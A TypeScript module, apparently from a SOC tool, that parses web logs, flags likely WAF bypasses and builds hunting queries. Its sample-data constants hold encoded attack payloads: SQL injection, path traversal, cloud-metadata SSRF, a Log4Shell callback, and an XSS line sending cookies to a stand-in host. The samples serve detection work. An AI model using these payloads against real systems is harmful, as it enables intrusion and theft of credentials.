import { parseCsvRows } from './ipFileParser';
import { UrlAnalysisResult, analyzeUrlPath, extractUrlFromText } from './urlPathAnalyzer';

export const MAX_URL_IMPORT_FILE_BYTES = 2 * 1024 * 1024; // 2 MB
export const MAX_BATCH_URL_COUNT = 40;

export interface ParsedBatchUrlEntry {
  url: string;
  method: string;
  statusCode: string;
  originNote?: string;
}

export interface BatchUrlParseSummary {
  entries: ParsedBatchUrlEntry[];
  duplicateCount: number;
  skippedLines: number;
  truncatedCount: number;
  sourceFormat: 'lines' | 'csv' | 'logs';
  fileName?: string;
}

export interface BatchUrlAnalysisRow {
  id: string;
  url: string;
  method: string;
  statusCode: string;
  originNote?: string;
  result: UrlAnalysisResult;
  categories: string[];
  isPotentialBypass: boolean;
}

export interface HttpStatusImpactAssessment {
  tone: 'danger' | 'warning' | 'success' | 'info';
  label: string;
  summary: string;
  followUpChecklist: string[];
}

export interface UrlSpotterQuery {
  id: string;
  title: string;
  purpose: string;
  index: 'activity' | 'violation';
  query: string;
}

function escapeSpotterValue(value: string): string {
  return value.replace(/\\/g, '\\\\').replace(/"/g, '\\"').trim();
}

/**
 * Safely defangs URLs/hosts so pasted indicators in tickets or chat are non-clickable.
 */
export function defangUrl(raw: string): string {
  const trimmed = raw.trim();
  if (!trimmed) return '';
  let out = trimmed
    .replace(/^https:\/\//i, 'hxxps://')
    .replace(/^http:\/\//i, 'hxxp://')
    .replace(/^ftp:\/\//i, 'fxp://');

  // Defang dots only in the authority/host portion (before the first path slash, query, or hash)
  const protoMatch = out.match(/^(hxxps?:\/\/|fxp:\/\/)([^/?#]+)(.*)$/i);
  if (protoMatch) {
    const [, scheme, authority, rest] = protoMatch;
    out = `${scheme}${authority.replace(/\./g, '[.]')}${rest}`;
  } else {
    // Also defang embedded IPv4 addresses or bare URLs in query/path text
    out = out.replace(
      /\b(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\b/g,
      '$1[.]$2[.]$3[.]$4'
    );
  }
  return out;
}

export function detectAttackCategories(result: UrlAnalysisResult): string[] {
  return Array.from(new Set(result.findings.map((f) => f.category)));
}

export function isBypassStatus(statusCode: string, findingsCount: number): boolean {
  if (findingsCount === 0) return false;
  return statusCode === '200' || statusCode === '201' || statusCode === '302' || statusCode === '500';
}

export function assessHttpStatusImpact(
  statusCode: string,
  findingsCount: number,
  riskScore: number
): HttpStatusImpactAssessment {
  const hasSignals = findingsCount > 0 || riskScore >= 35;

  if (hasSignals && (statusCode === '200' || statusCode === '201')) {
    return {
      tone: 'danger',
      label: `Potential WAF Bypass — HTTP ${statusCode} Returned`,
      summary:
        'Attack signatures matched a request that returned a success status code. Confirm immediately whether the backend actually executed the payload or returned a sanitized error/block page.',
      followUpChecklist: [
        'Inspect response body size (bytes out) in Huawei WAF or reverse-proxy logs for unexpected data disclosure.',
        'Check if the WAF policy ran in LOG_ONLY / Observation mode instead of Block mode for this URI.',
        'Pivot on the source IP in Securonix Spotter across the past 24h for follow-up enumeration or post-exploitation requests.',
        'Verify application, database, or API server logs around the exact timestamp for SQL errors, stack traces, or unusual file reads.',
      ],
    };
  }

  if (hasSignals && statusCode === '500') {
    return {
      tone: 'danger',
      label: 'Backend Error — Possible Payload Impact (HTTP 500)',
      summary:
        'A suspicious payload triggered an internal server error, which can indicate unhandled SQL/expression parsing, SSRF timeout, or crash attempts.',
      followUpChecklist: [
        'Pull backend application stack trace or container logs for the exact timestamp to verify whether input reached an interpreter or sink.',
        'Check if multiple 500 responses occurred from the same source IP (fuzzing or blind injection testing).',
        'Assess whether the endpoint exposes internal error details, database versions, or cloud metadata.',
        'Escalate to SOC L2 / AppSec if the payload reached a production database, template engine, or internal metadata IP.',
      ],
    };
  }

  if (hasSignals && statusCode === '302') {
    return {
      tone: 'warning',
      label: 'Redirect Response — Verify Target & Session (HTTP 302)',
      summary:
        'A request carrying attack indicators resulted in a redirect. Confirm whether it redirected to a login wall, an open-redirect destination, or a custom WAF challenge page.',
      followUpChecklist: [
        'Inspect the Location response header to rule out open redirect abuse or credential phishing.',
        'Confirm whether a valid session cookie accompanied the request.',
        'Pivot on the same client IP to check if the redirected target was subsequently requested with HTTP 200.',
      ],
    };
  }

  if (hasSignals && (statusCode === '403' || statusCode === '406' || statusCode === '429')) {
    return {
      tone: 'success',
      label: `Blocked at Control Layer — HTTP ${statusCode}`,
      summary:
        'The edge control (WAF / rate limiter / ACL) rejected this request. Still verify whether the same source IP bypassed the block using alternate encoding, headers, or sibling endpoints.',
      followUpChecklist: [
        'Check Securonix Spotter for HTTP 200/302/500 responses to the same normalized path or from the same source IP.',
        'Enrich the source IP in Threat Intelligence (VirusTotal & AbuseIPDB) to confirm scanner/botnet reputation.',
        'Confirm the WAF rule ID matches the detected attack category and consider temporary IP blocking if volume is high.',
      ],
    };
  }

  if (hasSignals && statusCode === '404') {
    return {
      tone: 'warning',
      label: 'Reconnaissance / Not Found — HTTP 404',
      summary:
        'The requested path returned 404, typical of automated scanning for exposed configs, backups, or admin panels. Verify no valid sibling endpoint responded with 200.',
      followUpChecklist: [
        'Hunt for sequential 404 bursts from the same source IP and User-Agent across sensitive paths (/.env, /actuator, /admin).',
        'Verify whether any related request from the same IP succeeded with HTTP 200 or 401.',
        'Classify as low-impact recon only after confirming no exposure and no lateral follow-up.',
      ],
    };
  }

  if (hasSignals && (statusCode === '400' || statusCode === '401')) {
    return {
      tone: 'warning',
      label: `Rejected Request — HTTP ${statusCode}`,
      summary:
        'The request was rejected due to malformed syntax or missing authentication, but it carries active attack indicators worth correlating against broader activity.',
      followUpChecklist: [
        'Check if the attacker retried with altered encoding or valid credentials shortly after this event.',
        'Correlate the User-Agent and source IP across authentication and WAF logs.',
      ],
    };
  }

  if (hasSignals) {
    return {
      tone: 'warning',
      label: 'HTTP Status Unknown — Confirm Edge Outcome',
      summary:
        'No HTTP response code was supplied. Retrieving the actual status code and WAF action (BLOCK vs LOG_ONLY) is required to determine whether the payload succeeded.',
      followUpChecklist: [
        'Run the Securonix Spotter bypass query below to retrieve responsecode, deviceaction, and bytes out.',
        'Verify whether any request matching this normalized path returned HTTP 200, 302, or 500.',
      ],
    };
  }

  return {
    tone: 'info',
    label: statusCode === 'Unknown' ? 'No Known Signatures — Verify Context' : `Baseline Response — HTTP ${statusCode}`,
    summary:
      'Static rules did not flag a known exploit pattern in this URL. Verify request volume, User-Agent rarity, and POST body payloads before dismissing.',
    followUpChecklist: [
      'Check if this path receives abnormal request volume or automated scraping (high count per source IP).',
      'Inspect HTTP POST/PUT request bodies and custom headers if available — static URL analysis only covers the URI.',
    ],
  };
}

export function buildSpotterQueriesForUrl(
  result: UrlAnalysisResult,
  method: string,
  statusCode: string
): UrlSpotterQuery[] {
  const pathTarget =
    result.normalizedPath && result.normalizedPath !== '/'
      ? result.normalizedPath
      : result.rawPath && result.rawPath !== '/'
      ? result.rawPath
      : result.originalInput.slice(0, 60);

  const safePath = escapeSpotterValue(pathTarget);
  const safeHost =
    result.host && result.host !== 'N/A' ? escapeSpotterValue(result.host) : '';
  const hostClause = safeHost ? ` AND destinationhostname CONTAINS "${safeHost}"` : '';
  const methodClause = method && method !== 'Unknown' ? ` AND requestmethod = "${escapeSpotterValue(method)}"` : '';

  const queries: UrlSpotterQuery[] = [
    {
      id: 'path-hits',
      title: 'Path Hits & Top Source IPs',
      purpose: 'Measure total volume, affected hosts, and top attacking source IPs hitting this path.',
      index: 'activity',
      query: `index = activity AND resourcegroupname CONTAINS "WAF" AND requesturl CONTAINS "${safePath}"${hostClause} | STATS COUNT BY sourceaddress, requestmethod, responsecode, deviceaction | TOP 25`,
    },
    {
      id: 'bypass-check',
      title: 'WAF Bypass / HTTP 200-500 Check',
      purpose: 'Identify any requests to this path that returned success (200/302) or backend errors (500) despite WAF inspection.',
      index: 'activity',
      query: `index = activity AND resourcegroupname CONTAINS "WAF" AND requesturl CONTAINS "${safePath}"${methodClause} AND responsecode IN ("200","201","302","500") | STATS COUNT BY sourceaddress, responsecode, deviceaction, requesturl | TOP 25`,
    },
    {
      id: 'ua-automation',
      title: 'User-Agent & Automation Hunt',
      purpose: 'Spot headless browsers, curl/sqlmap/nuclei scanners, or anomalous User-Agent rotation targeting this endpoint.',
      index: 'activity',
      query: `index = activity AND resourcegroupname CONTAINS "WAF" AND requesturl CONTAINS "${safePath}" | RARE requestclientapplication BY sourceaddress | TOP 20`,
    },
  ];

  // Add targeted indicator pivot if external IPs or suspicious domains were extracted
  const firstIp = result.extractedIocs.find((i) => i.type === 'IP');
  if (firstIp) {
    const safeIp = escapeSpotterValue(firstIp.value);
    queries.push({
      id: 'ioc-pivot',
      title: `Outbound / Callback Pivot (${firstIp.value})`,
      purpose: 'Check for outbound connections, DNS lookups, or SSRF callbacks to the embedded IP indicator.',
      index: 'activity',
      query: `index = activity AND (destinationaddress = "${safeIp}" OR sourceaddress = "${safeIp}" OR message CONTAINS "${safeIp}") | STATS COUNT BY resourcegroupname, devicehostname, eventoutcome | TOP 25`,
    });
  } else if (statusCode !== 'Unknown') {
    queries.push({
      id: 'violations-pivot',
      title: 'Related Securonix Violations',
      purpose: 'Find correlated policy alerts triggered around this URI path.',
      index: 'violation',
      query: `index = violation AND (requesturl CONTAINS "${safePath}" OR message CONTAINS "${safePath}") | STATS COUNT BY policyname, categoryseverity, sourceaddress | TOP 20`,
    });
  }

  return queries;
}

const VALID_METHODS = new Set(['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS']);
const URL_HEADER_RE = /^(url|uri|path|request[_\s-]?url|request[_\s-]?uri|request|endpoint|target)$/i;
const METHOD_HEADER_RE = /^(method|http[_\s-]?method|request[_\s-]?method|verb)$/i;
const STATUS_HEADER_RE = /^(status|status[_\s-]?code|http[_\s-]?status|response[_\s-]?code|code)$/i;

function normalizeMethod(raw: string | undefined, fallback: string): string {
  const upper = (raw || '').trim().toUpperCase();
  return VALID_METHODS.has(upper) ? upper : fallback;
}

function normalizeStatus(raw: string | undefined, fallback: string): string {
  const cleaned = (raw || '').trim();
  if (/^[1-5]\d{2}$/.test(cleaned)) return cleaned;
  return fallback;
}

function parseLogLine(
  line: string,
  defaultMethod: string,
  defaultStatus: string
): ParsedBatchUrlEntry | null {
  const trimmed = line.trim();
  if (!trimmed || trimmed.startsWith('#') || trimmed.startsWith('//')) return null;

  // 1. Common / Combined HTTP access log format: "GET /api/foo?a=1 HTTP/1.1" 200
  const accessMatch = trimmed.match(
    /"(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)\s+([^\s"]+)\s+HTTP\/[0-9.]+"\s+(\d{3})/i
  );
  if (accessMatch) {
    return {
      method: normalizeMethod(accessMatch[1], defaultMethod),
      url: accessMatch[2],
      statusCode: normalizeStatus(accessMatch[3], defaultStatus),
      originNote: 'Access log line',
    };
  }

  // 2. Key-value / JSON style lines: requesturl=/foo status=200 method=POST
  const kvUrl = trimmed.match(/(?:requesturl|request_url|uri|url)["']?\s*[:=]\s*["']?([^\s"',}]+)/i);
  if (kvUrl && (kvUrl[1].startsWith('/') || /^https?:\/\//i.test(kvUrl[1]))) {
    const kvMethod = trimmed.match(/(?:requestmethod|method)["']?\s*[:=]\s*["']?([A-Z]{3,7})/i);
    const kvStatus = trimmed.match(/(?:responsecode|status(?:_code)?|statusCode)["']?\s*[:=]\s*["']?([1-5]\d{2})/i);
    return {
      method: normalizeMethod(kvMethod?.[1], defaultMethod),
      url: kvUrl[1],
      statusCode: normalizeStatus(kvStatus?.[1], defaultStatus),
      originNote: 'Key-value log',
    };
  }

  // 3. Direct URL or raw URI path (optionally preceded by HTTP method and/or trailing status)
  const prefixed = trimmed.match(/^(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)\s+(\S+)(?:\s+([1-5]\d{2}))?$/i);
  if (prefixed && (prefixed[2].startsWith('/') || /^https?:\/\//i.test(prefixed[2]))) {
    return {
      method: normalizeMethod(prefixed[1], defaultMethod),
      url: prefixed[2],
      statusCode: normalizeStatus(prefixed[3], defaultStatus),
    };
  }

  if (trimmed.startsWith('/') || /^https?:\/\//i.test(trimmed)) {
    return {
      method: defaultMethod,
      url: trimmed.split(/\s+/)[0],
      statusCode: defaultStatus,
    };
  }

  // 4. Fallback extraction via analyzer's helper
  const extracted = extractUrlFromText(trimmed);
  if (extracted) {
    return {
      method: defaultMethod,
      url: extracted,
      statusCode: defaultStatus,
      originNote: 'Extracted from text',
    };
  }

  return null;
}

export function parseBatchUrlInput(
  text: string,
  defaultMethod: string,
  defaultStatus: string,
  fileName?: string
): BatchUrlParseSummary {
  const sanitized = text.replace(/^\uFEFF/, '').trim();
  if (!sanitized) {
    return { entries: [], duplicateCount: 0, skippedLines: 0, truncatedCount: 0, sourceFormat: 'lines', fileName };
  }

  const isCsvFile = Boolean(fileName && fileName.toLowerCase().endsWith('.csv'));
  const firstLine = sanitized.split(/\r?\n/)[0] || '';
  const looksLikeCsv =
    isCsvFile ||
    (firstLine.includes(',') &&
      firstLine
        .split(',')
        .some((col) => URL_HEADER_RE.test(col.trim().replace(/^"|"$/g, ''))));

  const rawEntries: ParsedBatchUrlEntry[] = [];
  let skippedLines = 0;
  let sourceFormat: BatchUrlParseSummary['sourceFormat'] = 'lines';

  if (looksLikeCsv) {
    sourceFormat = 'csv';
    const rows = parseCsvRows(sanitized);
    if (rows.length > 0) {
      const headers = rows[0].map((h) => h.trim());
      const urlIdx = headers.findIndex((h) => URL_HEADER_RE.test(h));
      const methodIdx = headers.findIndex((h) => METHOD_HEADER_RE.test(h));
      const statusIdx = headers.findIndex((h) => STATUS_HEADER_RE.test(h));
      const startIdx = urlIdx >= 0 ? 1 : 0;

      for (let i = startIdx; i < rows.length; i++) {
        const row = rows[i];
        const candidate = urlIdx >= 0 ? row[urlIdx] : row.find((c) => c.startsWith('/') || /^https?:\/\//i.test(c));
        if (!candidate || (!candidate.startsWith('/') && !/^https?:\/\//i.test(candidate))) {
          skippedLines++;
          continue;
        }
        rawEntries.push({
          url: candidate.trim(),
          method: methodIdx >= 0 ? normalizeMethod(row[methodIdx], defaultMethod) : defaultMethod,
          statusCode: statusIdx >= 0 ? normalizeStatus(row[statusIdx], defaultStatus) : defaultStatus,
          originNote: fileName ? `CSV row ${i + 1}` : `Row ${i + 1}`,
        });
      }
    }
  } else {
    const lines = sanitized.split(/\r?\n/);
    let sawLogFormat = false;
    for (const line of lines) {
      const t = line.trim();
      if (!t || t.startsWith('#') || t.startsWith('//')) continue;
      const parsed = parseLogLine(t, defaultMethod, defaultStatus);
      if (parsed) {
        if (parsed.originNote) sawLogFormat = true;
        rawEntries.push(parsed);
      } else {
        skippedLines++;
      }
    }
    sourceFormat = sawLogFormat ? 'logs' : 'lines';
  }

  // Deduplicate while preserving first occurrence
  const seen = new Set<string>();
  const unique: ParsedBatchUrlEntry[] = [];
  let duplicateCount = 0;

  for (const entry of rawEntries) {
    const key = `${entry.method}|${entry.statusCode}|${entry.url.toLowerCase()}`;
    if (seen.has(key)) {
      duplicateCount++;
      continue;
    }
    seen.add(key);
    unique.push(entry);
  }

  const truncatedCount = Math.max(0, unique.length - MAX_BATCH_URL_COUNT);
  return {
    entries: unique.slice(0, MAX_BATCH_URL_COUNT),
    duplicateCount,
    skippedLines,
    truncatedCount,
    sourceFormat,
    fileName,
  };
}

export function analyzeBatchUrls(entries: ParsedBatchUrlEntry[]): BatchUrlAnalysisRow[] {
  return entries
    .map((entry, idx) => {
      const result = analyzeUrlPath(entry.url, entry.method, entry.statusCode);
      return {
        id: `batch-${idx + 1}-${result.riskScore}`,
        url: entry.url,
        method: entry.method,
        statusCode: entry.statusCode,
        originNote: entry.originNote,
        result,
        categories: detectAttackCategories(result),
        isPotentialBypass: isBypassStatus(entry.statusCode, result.findings.length),
      };
    })
    .sort((a, b) => {
      if (a.isPotentialBypass !== b.isPotentialBypass) return a.isPotentialBypass ? -1 : 1;
      return b.result.riskScore - a.result.riskScore;
    });
}

export function formatUrlInvestigationBrief(
  result: UrlAnalysisResult,
  method: string,
  statusCode: string,
  sourceLabel?: string
): string {
  const statusAssessment = assessHttpStatusImpact(statusCode, result.findings.length, result.riskScore);
  const categories = detectAttackCategories(result);
  const lines: string[] = [
    `### URL / Path Attack Investigation Brief`,
    `- **Classification:** ${result.classification} (${result.severity}, Risk Score ${result.riskScore}/100)`,
    `- **Request:** \`${method}\` · **HTTP Status:** \`${statusCode}\` (${statusAssessment.label})`,
    `- **Defanged URL/Path:** \`${defangUrl(result.originalInput)}\``,
    `- **Normalized Path:** \`${result.normalizedPath}\` (Encoding depth: ${result.encodingDepth} pass${result.encodingDepth === 1 ? '' : 'es'})`,
  ];

  if (sourceLabel) {
    lines.push(`- **Origin Telemetry:** ${sourceLabel}`);
  }
  if (categories.length > 0) {
    lines.push(`- **Attack Categories:** ${categories.join(', ')}`);
  }

  lines.push('', `#### Matched Attack Signatures (${result.findings.length})`);
  if (result.findings.length === 0) {
    lines.push('- No static exploit signatures matched.');
  } else {
    for (const f of result.findings) {
      lines.push(`- **[${f.severity}] ${f.title}** (${f.mitreId}) in \`${f.location}\`: \`${f.matchedText}\``);
    }
  }

  if (result.evasionIndicators.length > 0) {
    lines.push('', `#### Evasion & Obfuscation Indicators`);
    for (const ev of result.evasionIndicators) {
      lines.push(`- ${ev}`);
    }
  }

  if (result.extractedIocs.length > 0) {
    lines.push('', `#### Extracted IOCs`);
    for (const ioc of result.extractedIocs) {
      lines.push(`- \`${defangUrl(ioc.value)}\` (${ioc.type})`);
    }
  }

  lines.push('', `#### Recommended Follow-Up`);
  for (const step of statusAssessment.followUpChecklist.slice(0, 4)) {
    lines.push(`- [ ] ${step}`);
  }

  return lines.join('\n');
}

export const SAMPLE_BATCH_URLS_TXT = `# Meridian SOC — Sample WAF Access Logs & Suspicious Paths
185.220.101.47 - - [30/Dec/2026:07:22:14 +0000] "GET /v1/orders?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users-- HTTP/1.1" 403 162
45.155.205.93 - - [30/Dec/2026:07:23:02 +0000] "GET /assets/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd%00.png HTTP/1.1" 200 4120
91.240.118.172 - - [30/Dec/2026:07:24:11 +0000] "GET /api/public/..;/..;/actuator/env HTTP/1.1" 200 8491
198.51.100.77 - - [30/Dec/2026:07:24:45 +0000] "GET /hooks/preview?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F HTTP/1.1" 500 512
103.21.244.18 - - [30/Dec/2026:07:25:01 +0000] "GET /.env.production HTTP/1.1" 404 196
203.0.113.15 - - [30/Dec/2026:07:25:19 +0000] "GET /api/v2/fare-estimate?origin=NYC&dest=BOS HTTP/1.1" 200 624
`;

export const SAMPLE_BATCH_URLS_CSV = `method,url,status_code,source_ip
GET,https://api.corp-portal.example/v1/orders?id=1%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--,403,185.220.101.47
GET,https://portal.corp.example/assets/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd%00.png,200,45.155.205.93
GET,https://hooks.corp.example/preview?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F,500,198.51.100.77
GET,https://auth.corp.example/login?user=%24%7Bjndi%3Aldap%3A%2F%2F185.220.101.47%3A1389%2FExploit%7D,400,185.220.101.47
GET,https://shop.corp.example/search?q=%3Cscript%3Efetch(%27https%3A%2F%2Fevil-drop.xyz%2Fc%3F%27%2Bdocument.cookie)%3C%2Fscript%3E&payload=Y2F0IC9ldGMvcGFzc3dk,200,91.240.118.172
GET,https://corp-portal.example/.env.production,404,103.21.244.18
`;
